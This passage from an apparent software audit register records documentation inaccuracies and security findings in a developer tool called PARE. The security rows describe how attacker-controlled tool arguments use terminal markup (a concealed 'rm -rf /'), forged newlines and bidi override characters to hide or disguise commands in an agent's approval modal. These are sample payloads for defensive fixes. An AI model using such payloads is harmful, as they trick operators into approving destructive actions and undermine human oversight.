CORRECT; ONLY THIS DOCSTRING IS INCOMPLETE** — `tests/test_publish_artifact_descriptor.py:228-229` reads "carrying its eight fields plus the retrieval line built from the DESCRIPTOR's host **and produced_at_project**", enumerating all ten. So the repo already contains the accurate sentence, nine lines of test away from the inaccurate one. A reader of the method concludes the workbench object carries no project attribution; it does, under `produced_at_project`, which is the key that makes a published descriptor attributable to a project at all. FIX SHAPE (stop the clock): the docstring is already one `content[...] =` behind the code and will fall further behind on the next added key. Stop enumerating — say it publishes the descriptor plus the locally-derived keys and point at `:906-908`, the three lines that build it, rather than listing their result. **FOUND BY THE DISPATCH, AND IT CORRECTED SYNTHESIS.** Synthesis verified the "eight fields" claim against `ARTIFACT_DESCRIPTOR_FIELDS` and the `produced_by` addition, concluded R5 was "exactly right", and **never checked what else `content` accumulates after `dict(descriptor)`**. Verifying the hard half of a claim is not verifying the claim. T6 of the agent.py recovery sub-audit. | `pare/agent.py:871-872` (vs `:906-908`; cf. `tests/test_publish_artifact_descriptor.py:228-229`, `agent_core/workers/artifacts.py:27`, `agent_core/workers/risk_pool.py:684-687`) | Low |
| W27 | **`_active_slug`'s DOCSTRING PROMISES `None` OUTSIDE A PROJECT; OUTSIDE A PROJECT IT RETURNS A SLUG DERIVED FROM PARE'S OWN STATE DIRECTORY, AND CREATES A FILE AS A SIDE EFFECT.** `pare/agent.py:323`: "The project the daemon most recently served, **or None outside one**." MEASURED, the whole chain, every link read: (1) `agent_core/capture/project.py:19-20` — when no project marker is found walking up from the channel's cwd, `resolve_capture_db` returns `(Path(xdg_state).resolve() / "captures" / f"{channel_id}.db", **False**)`, the second value being `is_project`. (2) `pare/capture_store.py:59-60` — `resolve()` does `db_path = Path(db_path).resolve()` then `self.last_db_path = db_path` **UNCONDITIONALLY**; the `if is_project:` gate is seven lines later at `:67`, so the NON-project fallback path is recorded in `last_db_path` just like a real project's. (3) `pare/agent.py:329-332` — `_active_slug` reads `last_db_path`, finds it non-None, skips its `return None`, and calls `read_or_create_slug(Path(db_path).parent)` = `read_or_create_slug(<xdg_state>/captures)`. (4) `pare/project_slug.py` — "Return the project's slug, **deriving and storing it on first use**": `slug_path = pare_dir / _SLUG_FILE` with `_SLUG_FILE = "project"` (`:42`, `:88`), and on a miss it `os.open(slug_path, os.O_WRONLY | os.O_CREAT | os.O_EXCL, 0o600)` — **a write**. `derive_slug` is pure and PERMISSIVE: it sanitizes `resolved.name` and appends a hash, so for `pare_dir.parent` = `<xdg_state>` = `${XDG_STATE_HOME:-~/.local/state}/pare` (`pare/agent.py:197-198`) it yields `pare-<hash>`, which `ARCTIC_BASE_SLUG_RE.fullmatch` accepts — **so it does NOT raise**, and `_active_slug`'s `except Exception → None` (`:334-336`) never fires. (5) `pare/agent.py:315` ships the result as `active_slug` into `self._heartbeat.beat(...)`. **CONSEQUENCE: a daemon serving no project publishes a plausible-looking project that does not exist, named after PARE's own state directory, identically for every non-project channel — and evaluating a read-shaped accessor CREATES `<xdg_state>/captures/project` on disk.** **WHY THIS RATES ABOVE W19, the other finding at this exact method.** W19 is Low and its first stated mitigation is "the value is honestly named (it IS the most recently served project)". That mitigation is precisely what fails here: there is no project, so the value names nothing real — ambiguity among several REAL projects is a different and lesser defect than a fabricated entity. **And the contract fails in the very case it was written to protect:** the docstring's accepted-risk rationale is "a daemon serving no project is a different fact from a dead daemon, and must not be reported as one" — the author wrote the `None` guarantee specifically to keep no-project legible, and the code defeats it exactly there. **RULE 19 CHECKED AND DOES NOT COVER IT:** "Best-effort by design" excuses imprecision, not a documented return value that cannot occur. **THE COUNTER-CASE FOR LOW, so the rating is auditable:** the value reaches only one operator-facing status field and no decision depends on it (W19's second mitigation does extend); `ctx.project_slug`, not `_active_slug`, is what `publish_finding` uses, so no external workbench is created from the fabricated name; and the written file is an inert 0o600 `project` file. The two things that still make it Medium are the fabricated identity and the fact that a read mutates the filesystem. **BETTER FIX SHAPE FOUND 2026-11-27 in the small-file sweep: THE CODEBASE ALREADY CONTAINS THE FUNCTION THAT ENCODES THIS INVARIANT, AND `_active_slug` BYPASSES IT.** `pare/project_slug.py:129-148` `resolve_project_slug(cwd, *, marker, home)` does the marker walk itself and, finding none, **raises `NoProjectError`** (`:145-148`) rather than deriving anything — and its docstring (`:131-136`) states exactly the invariant at stake: "The walk mirrors agent_core's `resolve_capture_db` -- same $HOME ceiling, same filesystem-root stop -- so the slug and the capture store always resolve to the same project. If they disagreed, findings would be published against one project while captures were written to another." **That invariant holds BECAUSE the slug path refuses to guess**, which is the property `_active_slug` throws away: it calls `read_or_create_slug(Path(db_path).parent)` directly, performing NO marker walk at all, so it answers for a directory the walk would have rejected. `_active_slug`'s existing `except Exception → None` (`:334-336`) would already convert a `NoProjectError` into the documented `None`, so routing through `resolve_project_slug` — or recording `is_project` beside `last_db_path` so the question can be answered without re-walking — restores the contract without new error handling. Prefer that to the original suggestion below, which is still correct but reinvents what `project_slug.py` already guarantees. ORIGINAL FIX SHAPE: `last_db_path` is recorded before the `is_project` branch, so the information needed to answer correctly is DISCARDED at `pare/capture_store.py:60` — carry `is_project` alongside it (or record the path only when `is_project`) and have `_active_slug` return `None` when it is false. Use `derive_slug`, not `read_or_create_slug`, in a status accessor: a reporting path should not create state. **FOUND INDEPENDENTLY BY SYNTHESIS AND BY THE T7 DISPATCH, which was given the question blind and reached the same five-step chain.** The reviewer's one error: it reported the created file as `<xdg_state>/captures/.pare/project`; there is no `.pare` component — `_SLUG_FILE` is `"project"` and it is joined directly to `pare_dir`. T7 of the agent.py recovery sub-audit. **FIXED 2026-11-27 in `90e172a` (medium round 4, with W24).** Took this row's BETTER fix shape -- `is_project` recorded beside `last_db_path` in `pare/capture_store.py`, so the question is answerable without re-walking -- plus one DEPARTURE from it, stated because it matters: the row says "Use `derive_slug`, not `read_or_create_slug`, in a status accessor", and `derive_slug` alone would be WRONG. A project may hold a HAND-CHOSEN slug in its `project` file, and `derive_slug` ignores it, so the accessor would report a different name from the workbench the operator has been reading -- a quieter version of the very defect this row is about. Added `read_slug` to `pare/project_slug.py` instead: the stored slug if present, else the derived one, and NO WRITE. Only the create half is dropped; the stored value stays authoritative. Pre-fix measurement reproduced: the fabricated slug was `'state-ff296dd5'`, named after the state directory and identical for every non-project channel. Four tests in `tests/test_active_slug_contract.py`, three verified FAILING first and one a KEEP (a real project IS still reported, so the fix cannot be "always return None"). The two consequences get SEPARATE tests because they are independent: the fabricated identity, and the filesystem write -- the latter asserted as a RELATIONSHIP (the set of files under the state dir is unchanged across the call) rather than by naming the file, so it survives a rename of `_SLUG_FILE`. A fourth test pins why the fabricated value was worse than an ambiguous one: both non-project channels must answer `None`, so it fails against any fix that merely made the fabricated names distinct. | `pare/agent.py:323` (vs `:329-332`, `:315`, `:197-198`; `pare/capture_store.py:59-60,67`; `pare/project_slug.py:42,88`; `agent_core/capture/project.py:19-20`) | **Medium** |
| W28 | **THE PANE-ACTIVITY MESSAGE EXPLAINS ITS OWN EXISTENCE WITH A LOCK THAT IS NOT ON THE THING IT NAMES, IS NOT TAKEN AT ALL FOR A NON-PROJECT STORE, AND WAS BUILT TO EXCLUDE A SECOND DAEMON RATHER THAN THE TUI.** `pare/protocol.py:16-18`, the `PaneActivityMessage` docstring: "One slice of operator-visible device activity, logged through the daemon **because the TUI cannot open the capture store itself — the daemon holds an exclusive flock on it** (`pare/capture_store.py:59-69`)." The CONCLUSION is right and is respected; the stated MECHANISM is false three independent ways, each measured. **(1) The flock is not on the capture store.** `_take_lock` (`pare/capture_store.py:83-87`) is `lock_path = pare_dir / "daemon.lock"`, `fh = open(lock_path, "w")`, `fcntl.flock(fh.fileno(), fcntl.LOCK_EX | fcntl.LOCK_NB)` — an advisory lock on a SIBLING file in the same directory. Nothing at the OS level stops any process from opening `capture.db`; a reader who tests the claim will find it opens fine. **(2) For a non-project store the lock is never taken.** `_take_lock` has exactly one caller — `:69`, inside `if is_project:` at `:67`. When the channel's cwd is outside a project, `resolve_capture_db` returns `is_project=False` (`agent_core/capture/project.py:19-20`) and the fallback store under `<xdg_state>/captures/` gets **neither** the `.gitignore` nor the lock. So the docstring's "the daemon holds an exclusive flock on it" is unconditional about something conditional — **the same `:67` gate that produces W27**. **(3) The lock was built to exclude another DAEMON, not the TUI**, and says so in its own failure text: `:90-91` raises `RuntimeError(f"another PARE daemon holds {lock_path}; refusing to share a ...")`. The docstring repurposes a daemon-vs-daemon interlock as a daemon-vs-TUI barrier, which it cannot be, because **the TUI never calls `_take_lock`** — nothing in `pare/tui/` references `CaptureStore`, `capture.db` or `daemon.lock` at all. **WHAT IS CORRECT, recorded so this is not read as broader than it is.** The TUI genuinely does not open the capture store — a grep of `pare/tui/` finds no reference to it — so the routing rule the docstring is defending is real and currently honoured. The TUI's own `flock` usage is a DIFFERENT lock for a different job (`pare/tui/daemon_lifecycle.py:21,316` on `pare-spawn.lock`, for daemon-spawn exclusion), which is easy to mistake for this one. And the cross-file citation `pare/capture_store.py:59-69` is **accurate**: `:59` begins the resolution and `:69` is the `_take_lock` call, so the range does bracket the mechanism it points at — a null result worth recording, since this register has four findings about citations that do not. **CONSEQUENCE, which is why it is filed rather than noted.** A developer adding a TUI feature that wants capture data reads this docstring, believes an OS-level lock stands between the TUI and the store, and has two ways to be wrong: they may abandon a safe read that would have worked, or — having tested that the file opens — conclude the lock claim is simply stale and add a direct WRITER, which is the one thing the single-writer design cannot survive. Neither mistake is caught by a test, because nothing asserts the barrier exists. **RULE 19 CHECKED AND DOES NOT COVER IT:** the docstring states the lock as fact, not as a best-effort or an accepted risk. FIX SHAPE (stop the clock): give the real reason and drop the mechanism — pane activity is logged through the daemon because the daemon is the capture store's single writer, and `daemon.lock` exists to stop a SECOND DAEMON from sharing a project's store. That stays true for a non-project store, where there is no lock, and does not invite a reader to test a barrier that is not there. **WHY LOW, not Medium:** no live misbehaviour — nothing opens the store from the TUI today; the lock does serve its actual purpose correctly; and the harm is a future developer's wrong inference rather than a reachable defect. Same class and severity as W16 and W17. Third instance in this audit of a docstring whose stated SAFETY MECHANISM is not the mechanism in the code. Small-file recovery sweep; found by synthesis while verifying the cross-file citation in this same docstring, which turned out to be the one accurate part of it. | `pare/protocol.py:16-18` (vs `pare/capture_store.py:67,69,83-87,90-91`; `agent_core/capture/project.py:19-20`; `pare/tui/daemon_lifecycle.py:21,316`) | Low |
| W29 | **"THE SLUG AND THE CAPTURE STORE ALWAYS RESOLVE TO THE SAME PROJECT" IS TRUE OF THE TWO WALKS AND FALSE OF THEIR CALLERS: THE MARKER IS NORMALIZED ON ONE SIDE AND PASSED RAW ON THE OTHER, 385 LINES APART IN ONE FILE.** `pare/project_slug.py:133-136`: "The walk mirrors agent_core's `resolve_capture_db` -- same $HOME ceiling, same filesystem-root stop -- so the slug and the capture store **always** resolve to the same project. If they disagreed, findings would be published against one project while captures were written to another." **THE WALKS DO MIRROR — that part is exact and is worth recording as a null result.** `resolve_project_slug` (`:138-144`) and `resolve_capture_db` (`agent_core/capture/project.py:11-18`) iterate `[cwd, *cwd.parents]`, break on `d == home or d == d.parent`, and test `(d / marker).is_dir()` — identical ceiling, identical stop, identical order, so given the same `cwd`, `home` and `marker` they return the same directory. **The divergence is in what the callers pass for `marker`.** **ALL THREE slug callers normalize a falsy marker to `".pare"`:** `pare/agent.py:581` `marker=self.config.project_marker or ".pare"`, `pare/tools/publish_finding.py:69` same, `pare/commands/health.py:92` `marker=getattr(cfg, "project_marker", None) or ".pare"`. **The capture-store side does NOT:** `pare/agent.py:195` is `marker=self.config.project_marker`, passed RAW into `CaptureStoreManager`, which hands it to `resolve_capture_db` unchanged (`pare/capture_store.py:56`). `:195` and `:581` read the same config field in the same file and treat it differently. **BOTH falsy values the field admits produce a live disagreement, for different reasons. `pare/config.py:42` is `project_marker: str | None = ".pare"`, so `None` is a DECLARED value of this field, and `resolve_capture_db` implements it deliberately — its body opens `if marker is not None:`, i.e. "no marker means do not look for a project at all".** (a) **`project_marker=None`** — the store skips the walk entirely and takes the per-launch fallback `<xdg_state>/captures/<channel_id>.db` with `is_project=False`, while the slug callers substitute `".pare"` and walk up to whatever project is above the cwd. Captures unscoped, findings published against a real project. (b) **`project_marker=""`** — worse, and MEASURED by execution rather than reasoned: `Path('/tmp') / ''` **is** `Path('/tmp')`, so `(d / "").is_dir()` is True at the FIRST iteration and `resolve_capture_db` returns `(cwd / '' / 'capture.db', True)` = `<cwd>/capture.db` flagged **is_project=True** — which means `resolve()` also writes a `.gitignore` and takes `daemon.lock` **in the cwd itself** (`pare/capture_store.py:67-69`). Meanwhile the slug walks for `.pare` and names the real ancestor project. **CONSEQUENCE: exactly the failure the docstring names as the reason the invariant matters** — "findings would be published against one project while captures were written to another" — reachable by one config value, with `publish_finding` performing the external write (`pare/tools/publish_finding.py:68-69` feeds this slug to `client.publish_report`). An operator who configures "no project scoping" gets it for captures and not for findings. **WHY LOW, not Medium, so the rating is auditable:** the shipped default is `".pare"` and both sides then agree, so nothing is wrong out of the box; the misdirected write goes to the project that genuinely contains the cwd rather than to an unrelated one, so no cross-project leak occurs; and the audited host sets only two `PARE_*` keys (D2), neither of them the marker. **THE CASE FOR MEDIUM, stated rather than suppressed:** `None` is a declared, implemented configuration that one side honours and the other silently overrides, and the result is an external publish to a project the operator asked not to use. FIX SHAPE (stop the clock): normalize ONCE. Either resolve the effective marker in config so `project_marker` is never falsy downstream, or drop the three `or ".pare"` fallbacks and let `None` mean the same thing on both sides. A docstring asserting that two walks agree should also say that it assumes identical ARGUMENTS, since the walks were never the fragile part. **FOUND VIA THE SMALL-FILE SWEEP DISPATCH, which reached the right conclusion on the wrong reasoning** — it answered "always survives: no" but argued it from `_active_slug` catching an exception, which does not happen (`_active_slug` never calls `resolve_project_slug`; that is W27's defect). Synthesis checked the callers because the reviewer pointed at caller behaviour, and the asymmetry was there. **Rule 45.** | `pare/project_slug.py:133-136` (vs `pare/agent.py:195` and `:581`, `pare/tools/publish_finding.py:69`, `pare/commands/health.py:92`, `pare/capture_store.py:56,67-69`, `pare/config.py:42`, `agent_core/capture/project.py:11-20`) | Low |
| W30 | **A TRUE SENTENCE WITH A MISREADABLE REFERENT: "CONFINED TO THIS ONE CALL SITE" IS CORRECT ABOUT THE PRIVATE-ATTRIBUTE WRITE AND FALSE ABOUT THE METHOD'S CALLERS, AND A REVIEWER DEMONSTRABLY TOOK THE WRONG ONE.** `pare/tui/app.py:474-479`, `_set_pane_daemon_session`: "Reaches `Pane._daemon_session` directly (private to `UartPane`, Task 9's file) **rather than adding a public setter there, since that file is out of scope for this task; confined to this one call site.**" **THE CLAIM IS TRUE AS THE AUTHOR MEANT IT, AND THIS ROW MUST NOT BE READ AS ASKING FOR A CODE CHANGE.** The sentence exists to justify one thing — reaching into another widget's private attribute instead of adding a setter in a file that was out of scope — and "confined to this one call site" is the bound on the COST of that choice: the private reach happens in exactly one place. Measured: `pane._daemon_session = session` appears at `:486` and nowhere else; a census of `_daemon_session` across `pare/tui/app.py` returns eight occurrences, of which `:434`, `:437` and `:476` are docstring prose, `:474` is the definition, `:485` is the `hasattr` guard, `:486` is the single write, and `:578` and `:835` are calls to the METHOD. **But "call site" is the wrong noun for an attribute write, and under its ordinary meaning — a place where a function is called — the sentence is false, because the method has TWO callers: `:578` on connect and `:835` on disconnect.** **WHAT MAKES THIS FILABLE RATHER THAN A STYLE NOTE IS THAT THE MISREADING IS DEMONSTRATED, NOT HYPOTHESISED.** The G4 dispatch counted the method's callers, found two, and filed "[Medium] Docstring falsely claims _set_pane_daemon_session is 'confined to this one call site'" as its headline finding, reasoning that it "could mislead future refactorers about the scope of changes needed". That is rule 41's "available wrong conclusion" test satisfied by observation: a careful reader spent its best finding on it. The cost is bounded — a refactorer greps and resolves it in seconds, and no product behaviour depends on the sentence — which is why this is Low and not Medium. **FIX SHAPE (documentation only, and it stops the clock): replace "call site" with the thing actually bounded — "the only place that reaches in", or "confined to the single assignment below".** That phrasing cannot go stale when a third caller is added, whereas a count of callers would. **DO NOT "fix" this by adding a public setter to `UartPane`**: the docstring records that as a deliberate scope decision, and W-class findings are about what the prose says, not about the design it describes. G4 group (signals/session) of the `pare/tui/app.py` recovery sub-audit; the underlying claim was adjudicated CONSISTENT by synthesis before the dispatch ran, and this row exists because the dispatch read the same sentence the other way. | `pare/tui/app.py:478-479` (vs `:486`, `:578`, `:835`) | Low |
| W31 | **A 154-LINE STALE CITATION THAT LANDS ON CODE ABOUT THE SAME SUBJECT, WHICH IS WHAT MAKES IT WORSE THAN A DANGLING ONE.** `pare/tui/app.py:436-440`, in `_build_uart_pane`'s docstring explaining the crash this pane's construction was changed to avoid: "`_log_activity` (**`pare/tui/panes/uart.py:290-312`**) calls `self._daemon_session.send(msg)` with no guard for 'session exists but never connected' -- that reaches `DaemonConnection.send`'s `assert self.writer is not None, "connect() before send()"` (agent_core/client.py:53) uncaught, inside a Textual poll-timer callback, which crashes the app." **MEASURED: `_log_activity` is at `pare/tui/panes/uart.py:444`, not `:290-312` — a drift of about 154 lines in a 491-line file.** What actually occupies `:290-312` today is the pane's error-RENDERING cluster: `on_error` (`:291-292`), `on_attach_error` (`:294-304`), `_mark` (`:306-307`) and the head of `_append` (`:309`). **THE REST OF THE SENTENCE IS EXACT, WHICH IS WHY ONLY THE RANGE IS FILED.** The cross-repo half was re-verified character for character: `agent_core/client.py:53` is `assert self.writer is not None, "connect() before send()"`, message string included, and the call path is real — `uart.py:_log_activity` -> `self._daemon_session.send(msg)` -> `pare/tui/session.py:102-110` `send`, whose body is `await self._conn.send(msg)` -> that assert. So this is a pointer defect, not a mechanism defect, and **nobody should 'fix' the described behaviour.** **WHY THIS IS WORSE THAN A CITATION POINTING AT NOTHING, and the reason it is filed rather than noted:** a reader chasing "session exists but never connected" follows the range and lands on `on_attach_error` (`:294-304`), whose own docstring is about "A failed CONNECT (the pane never attached)". That is topically adjacent enough to read as confirmation — the reader believes they have arrived, finds no `send` and no guard there, and can conclude either that the mechanism has been fixed or that the connect-failure path is where the protection lives. Neither is true: the actual protection is structural and lives in `app.py` (`:469` constructs the pane with `daemon_session=None`, and `:578` attaches the real session only after `:576` sets `_daemon_connected = True`, with `:835` detaching on disconnect), while `uart.py:454`'s `if self._daemon_session is None: return` guards only the NO-SESSION case and NOT the unconnected-session case the docstring names. A dangling range sends the reader back to grep; this one does not. **FIX SHAPE, and it stops the clock: drop the range and keep the method name** — the sentence already says `_log_activity`, which is unambiguous in that file, so `(pare/tui/panes/uart.py)` or no parenthetical at all carries the same information and cannot rot. Converting it to `:444` only resets the clock; `uart.py` is a churning file and this citation has already moved once. Consistent with the register's citation-rot ruling: the cited region's churn, not the citation's age, predicts the rot. G2 group (`_build_uart_pane`) of the `pare/tui/app.py` recovery sub-audit; found by synthesis while tracing the crash chain, BEFORE the G2 dispatch's RETURN arrived and with nothing about it in the generated context that dispatch was reading. | `pare/tui/app.py:436` (vs `pare/tui/panes/uart.py:444`, `:290-312`) | Low |
| W32 | **"TESTS PASS A TMP PATH" IS TRUE OF ONE TEST FILE AND FALSE OF THE OTHER, AND THE CONSEQUENCE IS MEASURED: EIGHT APPS READ THIS DEVELOPER'S REAL `~/.config` AT MOUNT, DIVERGING FROM CI.** `pare/tui/app.py:352-354`, `PareTUI.__init__`'s docstring: "`tui_config_path` is the preferences file (default `$XDG_CONFIG_HOME/pare/tui.json`); **tests pass a tmp path**." **CENSUS, by file:** `tests/test_tui_operator_fixes.py` constructs `PareTUI(` 4 times and mentions `tui_config_path` 18 times — isolated, and its module docstring at `:9` states the intent outright: "tmp `tui_config_path` (nothing touches the real `~/.config`)". `tests/test_tui_app_integration.py` constructs `PareTUI(` **8 times and mentions `tui_config_path` ZERO times**, including the `_make_auto_spawn_app` helper at `:465-473`. Those eight therefore fall through `app.py:382-385` to `default_tui_config_path(os.environ)`. **MEASURED ON THIS HOST, not inferred:** `XDG_CONFIG_HOME` is unset, so `pare/tui/prefs.py:25-27` resolves to `~/.config/pare/tui.json`; that file EXISTS (`-rw------- 28 bytes, Oct 12`) and contains `{"theme": "ansi-light"}`. `ansi-light` is a built-in Textual theme, so it survives `_load_theme`'s `available_themes` validation at `app.py:869` and `:875-876` sets `self._saved_theme` and `self.theme`. **So on this machine those eight apps mount with `theme = "ansi-light"` while a clean CI runner mounts them on Textual's default — a divergence in global UI state leaking in from the developer's home directory.** **WHAT IS NOT CLAIMED: no test failure is demonstrated.** The integration assertions sampled are on text and state (`daemon_state == "up"`, transcript prefixes), not on rendered colour, and the suite is green here; the finding is the leaked state and the false claim, not a known breakage. **THE WRITE PATH IS REAL BUT NOT CURRENTLY TRIGGERED, and the reason is a guard worth knowing about:** `watch_theme:881-882` is `if theme == getattr(self, "_saved_theme", theme): return`, whose getattr default makes the FIRST theme change always compare equal — so neither the load above nor Textual's own initial assignment writes. **A test that changed the theme a second time WOULD call `save_theme` against the developer's real `~/.config/pare/tui.json`.** That is the escalation condition to watch for, not a present defect. **FIX SHAPE, AND IT IS THE OPPOSITE OF MOST W-CLASS FINDINGS: fix the CODE, not the prose.** The docstring states the correct policy and `test_tui_operator_fixes.py:9` states it again; `test_tui_app_integration.py` is the party out of line. Give that file the same `kwargs.setdefault("tui_config_path", tmp_path / ...)` treatment its sibling uses at `:74`, or set `XDG_CONFIG_HOME` to a tmp dir in a session fixture — the latter stops the clock for every future default-path preference, not just the theme. **Do NOT soften the docstring to "some tests pass a tmp path"**: that would document the leak instead of closing it. G6 group (`PareTUI.__init__`) of the `pare/tui/app.py` recovery sub-audit. **CREDIT AND A CORRECTION: the G2+G6 dispatch found this and synthesis had not.** Synthesis adjudicated the same lead CONSISTENT after finding the tmp path in `test_tui_operator_fixes.py` and never checked the second file — the rule 42 failure mode exactly, one audit session after rule 42 was written. The dispatch marked it PARTIALLY HOLDS with the right reason. | `pare/tui/app.py:353-354` (vs `tests/test_tui_app_integration.py:465-473`, `tests/test_tui_operator_fixes.py:9,74`, `pare/tui/prefs.py:25-27`) | Low |

## X — security

STEP-8 NOTE (2026-11-26): this paragraph read "Six confirmed" and described
the class as "one shape repeated". **Both halves had rotted, and the register
was carrying the exact defect it files against the product** (the W-class stale
literal — W13's "ELEVEN tools", D1's pinned model string). The count is dropped
rather than corrected to today's value, per this audit's own stop-the-clock
rule: run `grep -cE '^\| X[0-9]+ \|' docs/audit/findings.md` for the number.
The shape claim is scoped to the rows it actually describes.

**X1-X6 are one shape repeated:** attacker-influenced text reaches a
Rich/Textual sink that interprets or forwards it. **X7 and X8 are NOT that
shape** and must not be read as instances of it — X7 is shell metacharacter
injection into a command the operator is documented to paste
(`pare/agent.py:907`), and X8 is a specified injection boundary that was built,
is used by the sibling agent, and is never called by PARE. They share the class
letter because both are security findings, not because they share a mechanism. Two INDEPENDENT
holes exist at every such sink and a sink needs both defences — (1) bracket
markup, closed by `markup=False` or by escaping, and (2) RAW ESC BYTES, closed
ONLY by a byte filter. Rich emits raw ESC verbatim through `Text()`,
`Text.from_markup()` AND `Markdown()`, all three measured on installed Textual
8.2.8 / Rich. Ground truth by `inspect.signature`: `Static.__init__` markup
default is **True**; `RichLog.__init__` markup default is **False**.

| # | Finding | Where | Severity |
|---|---|---|---|
| X1 | An attacker-controlled tool argument can CONCEAL ITSELF in the approval modal. `clip_args` strips control chars (`sanitize.py:34`) but does not escape `[`/`]`, and `approval.py:99` renders its output in a `Static`, which defaults to `markup=True`. MEASURED: `clip_args({"cmd": "[conceal]rm -rf /[/conceal] ls"})` renders to `cmd=\x1b[8mrm -rf /\x1b[0m ls` — SGR 8 is the terminal's conceal attribute, theme-independent, so the operator reads `cmd= ls` and approves a command they cannot see. `[link=...]` yields a live hyperlink. The bypass shape is the instructive part: the module strips ESC from its INPUT, but the markup it passes through makes the RENDERER emit the escape — a byte filter cannot defend a sink that interprets its output as a language. The project already owns the defence and applies it once: `markup=False` occurs EXACTLY ONCE in `pare/` (`app.py:403`, the transcript), which is why `transcript.py:56` is not exposed on this axis. `tests/test_tui_approval.py:291-310` is VACUOUS for this (its ESC/BEL payload leaves `[31m`, not a valid Rich tag, and the equality assertion is true by construction — do not cite it as coverage). Fix: escape markup in `clip_args`, or `markup=False` at `approval.py:99` — but see the section header: that closes only the markup half. Filed by SYNTHESIS in dispatch 42; the subagent found the vector at [X][Medium] and synthesis raised it on the SGR-8 measurement — the audit's first upward severity correction. **FIXED 2026-11-27 in `70d751f` (round 3 of 3).** Closed by `markup=False` on every `Static` the modal mounts, which is the project's own existing defence (`app.py:403`) applied here. NOT closed inside `clip_args`, the row's other suggestion: its output also feeds `widgets/transcript.py:56` into a `markup=False` `RichLog`, where escaped brackets would render as literal backslash noise in every tool line. Regression tests assert on the RENDERED visual, never on `Static.content`; `tests/test_tui_approval.py:291` now carries a docstring recording that it is vacuous for this row. | `pare/tui/sanitize.py:28-41` (+ `pare/tui/widgets/approval.py:99`) | High |
| X2 | `_UNSAFE` (`sanitize.py:15`) preserves `\n` and `\t`, and `clip_args` reuses it, so a newline in an argument VALUE forges a second rendered line in the approval modal. MEASURED: a value `"ok\ndeclared=low  effective=low"` renders a line imitating the modal's own tier line. LOW because the REAL tier `Static` (`approval.py:91-94`) sits ABOVE the args `Static` (:99), is not attacker-controlled, and cannot be concealed via X1 (different widget) — so the forgery adds a contradictory line rather than replacing the true one. The `\n`/`\t` exemption is justified at `:12-14` for `for_display`; the defect is that `clip_args` inherits an exemption only `for_display` needs. The CLI it claims to mirror strips `\n` (`agent_core/adapters/cli.py:31`). Dispatch 42 brief question Q-A, WHICH THE SUBAGENT DID NOT ANSWER; adjudicated by synthesis. **FIXED 2026-11-28 in `bf3b399`.** Re-measured live first: `\n` and `\t` both still survived `clip_args`. Fixed with a SEPARATE `_UNSAFE_ARGS = [\x00-\x1f\x7f-\x9f]` rather than by widening the shared `_UNSAFE`, and the distinction is load-bearing, not stylistic: MUTATION-TESTED, widening `_UNSAFE` instead makes `for_display` flatten UART board output into a single line and is killed by three tests, one of them pre-existing. Four tests, three verified RED pre-fix; the fourth is the over-fix guard and passes pre-fix by design. The mirror test asserts a RELATIONSHIP against agent_core's `_sanitize_args` (whatever upstream strips, PARE must strip) rather than a literal, scoped to control characters because the two differ above `\x7f` by design -- so it says PARE is no WEAKER than upstream rather than that they agree -- and it named the defect exactly: `{'\n', '\t'}`. | `pare/tui/sanitize.py:15, :34` (+ `approval.py:91-94`) | Low |
| X3 | U+202A–U+202E and U+2066–U+2069 are above the regex's `\x9f` ceiling and survive BOTH `clip_args` and `for_display` — the Trojan-Source class (CVE-2021-42574). The real bytes reaching the tool are correct; only the display misleads. Synthesis corrected the subagent's illustration: U+202E reverses the run that FOLLOWS it, so `/tmp/` + RLO + `gnp.exe` displays as `/tmp/exe.png` — an `.exe` that reads as a `.png` — not the "gnp.exe/tmp/" the subagent wrote. Dispatch 42. **FIXED 2026-11-28 in `d8a8825`**, at the owner's chosen scope: overrides + isolates + MARKS, 12 codepoints (U+202A-202E, U+2066-2069, U+200E/F, U+061C), in BOTH filters. Re-measured live first -- all 12 still passed through byte-identically, and the fix had to cover `clip_args` as well as `for_display_text`, which this row's single fix site does not say. **THE SCOPE BOUNDARY IS THE FINDING'S REAL CONTENT:** U+200C ZWNJ and U+200D ZWJ are deliberately EXCLUDED, because MEASURED, removing them splits a family emoji into two glyphs and changes the spelling of a Persian word -- and PARE renders strings extracted from APKs, so they are content, not decoration. Mutation-tested: adding the joiners is killed by five tests. **SUBSTITUTION IS FORCED, NOT PREFERRED:** U+FFFD is the only length-preserving option, and X6's fix assigns `for_display_text(...)` to a rich `Text.plain` at `app.py:302`, so deletion (13->12) or a visible `<RLO>` marker (13->17) would shift every span in the live `Text.assemble` caller at `app.py:807`. It is also better on merit -- the operator sees `/tmp/<FFFD>gnp.exe`, which shows the true order AND that something was removed, where deletion gives `/tmp/gnp.exe` and erases the evidence. **A SOURCE-ENCODING HAZARD FOUND WHILE FIXING IT:** in a Python 3 raw string `\uXXXX` IS processed while `\xXX` is NOT, so the obvious fix -- appending `\u202a-\u202e` to the existing `r"[\x00-...]"` -- embeds LITERAL INVISIBLE BIDI CHARACTERS into the source of the sanitiser meant to remove them. Measured; it produced an unreviewable character class. The filter is therefore built from an integer tuple, and a test guards the whole `pare/` and `tests/` tree. `clip_args` replaces PER CLASS -- C0 to a space (mirroring upstream, since a stripped tab reading as a space misleads nobody), bidi to U+FFFD, because the approval modal is where the operator AUTHORISES the call and the first version rendered the attack as `path=/tmp/ gnp.exe`, which reads as a path containing a space. That was caught by measuring the end state, not by a test, and is now pinned by one. **NOT CLOSED BY THIS:** homoglyph confusables (Cyrillic `a` for Latin `a`) are the same deception class and cannot be addressed by filtering at all -- stated in the code so nobody reads this as closing the class. 35 tests; RED verified BEHAVIOURALLY by committing the tuple first WITHOUT wiring it in (25 failed, 9 passed) rather than accepting a collection error as red, and all nine guards verified by mutation with each mutation confirmed landed by grep first. New rules 65, 66. **REVIEWED by dispatch `x3`, which did NOT break the fix** -- it confirmed the length-preservation constraint, confirmed the compiled pattern, and found no third unsanitised sink (`df925dd`). Of four findings, two refuted by one command each: F1 claimed U+061C had been renamed to "ALPHABETIC SIGN" so the name oracle would fail (measured on unicodedata 15.0.0 it is `ARABIC LETTER MARK`, and the test passing is the refutation), and F4 claimed no test exercises `_PareRenderer.format_message` while admitting in the same paragraph that the test file "was not among the files reviewed" -- it holds 10 such tests. F2 CORRECT and taken: my own source-cleanliness scan said "the whole tree" and walked two directories, missing 18 files; now derived by walking the root with a `> 50 files` floor, 144 scanned. F3's claim was wrong (the X6 tests DO drive real widgets via `render_lines`) but its residue was real -- those tests predate X3 and assert only ESC, so nothing covered bidi through the Markdown rebuild or the `Text` span arm. **AND THE TEST I WROTE TO CLOSE THAT GAP WAS WRONG IN THE WAY 